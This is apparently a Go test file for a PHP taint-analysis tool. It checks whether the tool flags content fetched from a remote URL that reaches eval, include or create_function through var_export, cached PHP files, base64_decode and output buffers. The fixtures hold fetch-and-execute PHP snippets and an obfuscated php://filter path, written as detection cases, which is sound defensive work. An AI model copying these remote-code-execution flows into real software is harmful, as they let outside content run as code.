package phptaint

import "testing"

func TestExportRequiresBuiltinTrue(t *testing.T) {
	for name, tc := range map[string]struct {
		src  string
		want int
	}{
		"alias":         {"use const LIB_FLAG as true; eval('return ' . var_export(curl_exec($c), true) . ';');", 1},
		"group alias":   {"use Lib\\{const FLAG as TRUE}; eval('return ' . var_export(curl_exec($c), TRUE) . ';');", 1},
		"qualified":     {"use const LIB_FLAG as true; eval('return ' . var_export(curl_exec($c), \\true) . ';');", 0},
		"before import": {"eval('return ' . var_export(curl_exec($c), true) . ';'); use const LIB_FLAG as true;", 0},
		"other case":    {"use const LIB_FLAG as true; eval('return ' . var_export(curl_exec($c), TRUE) . ';');", 0},
	} {
		t.Run(name, func(t *testing.T) {
			got := analyzedResults(t, "<?php namespace App; "+tc.src)
			if len(got) != tc.want {
				t.Errorf("got %+v, want %d findings", got, tc.want)
			}
		})
	}
}

func TestExportContextMustBeKnown(t *testing.T) {
	for name, src := range map[string]string{
		"form feed after opening tag": `file_put_contents($f, "<?php\freturn " . var_export($r, true) . ';'); include $f;`,
		"unknown parameter list":      `create_function($args, 'return ' . var_export($r, true) . ';');`,
		"dynamic conversion":          `eval('return ' . var_export($convert($r), true) . ';');`,
		"indirect conversion":         `$v = call_user_func($convert, $r); eval('return ' . var_export($v, true) . ';');`,
		"encoded filter":              `$f = "\x70hp\x3a//filt" . "er/resour" . "ce=cache.php"; file_put_contents($f, '<?php return ' . (int)$r . ';'); include $f;`,
		"json":                        `file_put_contents($f, '<?php return ' . json_encode($r) . ';'); include $f;`,
		"serialized":                  `file_put_contents($f, '<?php return ' . serialize($r) . ';'); include $f;`,
		"stored code":                 `$code = '<?php return ' . var_export($r, true) . ';'; file_put_contents($f, $code); include $f;`,
		"split filter":                `$f = 'php' . '://filter/resource=cache.php'; file_put_contents($f, '<?php return ' . var_export($r, true) . ';'); include $f;`,
	} {
		t.Run(name, func(t *testing.T) {
			analyzedFlowReport(t, remoteText+src)
		})
	}
}

func TestExportedValueReachesDecoder(t *testing.T) {
	const code = `'<?php return ' . var_export($r, true) . ';'`
	const write = `file_put_contents('cache.php', ` + code + `); `
	for name, src := range map[string]string{
		"by reference helper":   write + `function copyTo(&$v, $input) { $v = $input; } copyTo($out, include 'cache.php'); eval(base64_decode($out));`,
		"compound reference":    `function load(&$out, $r) { ` + write + `$out .= include 'cache.php'; } load($x, $r); eval(base64_decode($x));`,
		"reference":             write + `$v =& $alias; $v = include 'cache.php'; eval(base64_decode($alias));`,
		"returned by reference": `function load(&$out, $r) { ` + write + `$out = include 'cache.php'; } load($x, $r); eval(base64_decode($x));`,
		"shared path":           write + `function load() { return require 'cache.php'; } eval(base64_decode(load()));`,
		"shared in reverse order": `function load() { return include __DIR__ . '/cache.php'; }
			function save($r) { file_put_contents(__DIR__ . '/cache.php', ` + code + `); }
			save($r); eval(base64_decode(load()));`,
		"read bytes":       write + `$v = file_get_contents('cache.php'); eval(base64_decode($v));`,
		"read into handle": write + `$h = fopen('cache.php', 'r'); eval(base64_decode(stream_get_contents($h)));`,
		"read lines":       write + `eval(base64_decode(file('cache.php')[0]));`,
		"property": write + `class Cache { function fill() { $this->v = include 'cache.php'; }
			function run() { eval(base64_decode($this->v)); } }`,
		"second file":        write + `file_put_contents('next.php', base64_decode(include 'cache.php')); include 'next.php';`,
		"nested export":      write + `$v = include 'cache.php'; $x = eval('return ' . var_export($v, true) . ';'); eval(base64_decode($x));`,
		"result versus path": `file_put_contents(is_string($f), ` + code + `); eval(base64_decode(include is_string($f)));`,
	} {
		t.Run(name, func(t *testing.T) {
			got := analyzedResults(t, remoteText+src)
			sink := "eval"
			if name == "second file" {
				sink = "include"
			}
			if len(got) != 1 || got[0].Sink != sink || got[0].Confidence != ConfidenceCertain || got[0].Basis != BasisLiteral {
				t.Errorf("got %+v, want one Certain %s from a literal URL", got, sink)
			}
		})
	}
}

func TestExportedReferenceOutput(t *testing.T) {
	const load = `function load(&$out, $r) { $v = eval('return ' . var_export($r, true) . ';'); $out = $v; } `
	for name, src := range map[string]string{
		"named":    `load(r: $r, out: $x); eval(base64_decode($x));`,
		"property": `load($o->x, $r); eval(base64_decode($o->x));`,
	} {
		t.Run(name, func(t *testing.T) {
			got := analyzedResults(t, remoteText+load+src)
			if len(got) != 1 || got[0].Sink != "eval" || got[0].Confidence != ConfidenceCertain {
				t.Errorf("got %+v, want one Certain eval", got)
			}
		})
	}
}

func TestExportedFilesStaySeparate(t *testing.T) {
	const write = `file_put_contents($f, '<?php return ' . var_export($r, true) . ';'); `
	for name, src := range map[string]string{
		"different key": write + `eval(file_get_contents('local')); `,
		"reference input": `function readValue(&$in) { $x = eval('return ' . var_export($in, true) . ';'); }
			readValue($r); readValue($clean); eval($clean);`,
		"fixed file as data": `file_put_contents('cache.php', '<?php return ' . var_export($r, true) . ';');
			function readValue() { return include 'cache.php'; } echo readValue(); eval('return 1;');`,
	} {
		t.Run(name, func(t *testing.T) {
			if got := analyzedResults(t, remoteText+src); len(got) != 0 {
				t.Errorf("got %+v", got)
			}
		})
	}
}

func TestExportedFileLocalReadInOtherScope(t *testing.T) {
	got := analyzedResults(t, remoteText+`file_put_contents($f, '<?php return ' . var_export($r, true) . ';');
		function other() { return file_get_contents($f); } eval(other());`)
	if len(got) != 1 || got[0].Basis != BasisUnresolved || got[0].Confidence != ConfidenceLow {
		t.Errorf("got %+v, want only the unresolved read", got)
	}
}

func TestPrintedExport(t *testing.T) {
	for name, src := range map[string]string{
		"omitted":    `ob_start(); var_export($r); eval(base64_decode(ob_get_clean()));`,
		"false":      `ob_start(); var_export($r, false); eval(base64_decode(ob_get_contents()));`,
		"unknown":    `ob_start(); var_export($r, $flag); eval(base64_decode(ob_get_flush()));`,
		"two writes": `ob_start(); var_export($r); var_export(1); eval(base64_decode(ob_get_clean()));`,
		"helper":     `function printData() { ob_start(); var_export(file_get_contents('http://203.0.113.5/p')); return ob_get_clean(); } eval(base64_decode(printData()));`,
	} {
		t.Run(name, func(t *testing.T) {
			got := analyzedResults(t, remoteText+src)
			if len(got) != 1 || got[0].Sink != "eval" || got[0].Confidence != ConfidenceCertain || got[0].Basis != BasisLiteral {
				t.Errorf("got %+v, want the printed content at the decoder", got)
			}
		})
	}
}

func TestBufferWithoutPrintedExport(t *testing.T) {
	for name, src := range map[string]string{
		"returned":        `ob_start(); var_export($r, true); eval(ob_get_clean());`,
		"before":          `ob_start(); var_export(1); $v = ob_get_contents(); var_export($r); eval($v);`,
		"separate result": `ob_start(); var_export($r); $v = var_export(1, false); ob_get_clean(); eval($v);`,
		"other scope":     `function printData($v) { var_export($v); } ob_start(); eval(ob_get_clean());`,
	} {
		t.Run(name, func(t *testing.T) {
			if got := analyzedResults(t, remoteText+src); len(got) != 0 {
				t.Errorf("got %+v", got)
			}
		})
	}
}
